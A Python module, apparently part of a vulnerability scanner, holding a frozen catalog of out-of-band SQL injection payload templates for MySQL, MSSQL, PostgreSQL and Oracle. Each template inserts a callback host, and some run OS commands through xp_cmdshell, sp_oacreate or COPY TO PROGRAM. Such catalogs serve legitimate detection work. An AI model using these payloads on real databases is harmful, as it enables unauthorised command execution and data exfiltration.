# -*- coding: utf-8 -*-
"""Axiom-owned OOB (out-of-band) SQLi payload catalog.

Frozen deterministic snapshot of Aimy ``tools.sqli_oob.OOB_PAYLOADS``.

This is the peripheral *data* source that was contracted-adapted from the live
Aimy OOB detector to an Axiom-owned deterministic catalog. The payload **text**
is preserved verbatim (byte-for-byte runtime values); only the surrounding
OOB *transport* (HTTPServer / UDP / threading / callback receiver) is deferred
to a canonical injected OOB transport.

Detection logic (payload -> injected-``sess`` GET -> response verdict) lives in
``axiom.oracle.detectors.sqli_oob`` and is pure; this module only owns the
frozen template table.
"""
from __future__ import annotations

from typing import Dict

# Frozen deterministic OOB template catalog (str -> str). Runtime values are
# byte-for-byte identical to the Aimy source snapshot (A4-NEXT13 MIGRATABLE).
# Keys are the Aimy payload-type identifiers; values are SQL templates carrying
# exactly one ``%s`` host/domain insertion point.
OOB_PAYLOADS: Dict[str, str] = {
    "mysql_dns": "LOAD_FILE('\\\\%s\\file')",
    "mysql_unc": "SELECT LOAD_FILE('\\\\%s\\test')",
    "mssql_xp_cmdshell": "EXEC xp_cmdshell 'ping %s'",
    "mssql_sp_oacreate": "DECLARE @o INT; EXEC sp_oacreate 'wscript.shell',@o OUT; EXEC sp_oamethod @o,'run','ping %s',0",
    "mssql_openrowset": "SELECT * FROM OPENROWSET('SQLOLEDB','%s';'sa';'password','SELECT 1')",
    "mssql_bulk_insert": "BULK INSERT test FROM '\\\\%s\\file'",
    "postgres_copy": "COPY (SELECT 1) TO PROGRAM 'ping %s'",
    "postgres_dblink": "SELECT dblink_connect('host=%s')",
    "postgres_lo_export": "SELECT lo_export(1,'\\\\%s\\file')",
    "oracle_utl_http": "SELECT UTL_HTTP.request('http://%s/test') FROM dual",
    "oracle_utl_inaddr": "SELECT UTL_INADDR.get_host_name('%s') FROM dual",
    "oracle_utl_smtp": "SELECT UTL_SMTP.open_connection('%s',25) FROM dual",
    "oracle_dbms_ldap": "SELECT DBMS_LDAP.init('%s',389) FROM dual",
}


def oob_payloads() -> Dict[str, str]:
    """Return the frozen OOB template catalog (a fresh dict view each call)."""
    return dict(OOB_PAYLOADS)


def oob_payload_types() -> list:
    """Return the deterministic payload-type ordering."""
    return list(OOB_PAYLOADS)
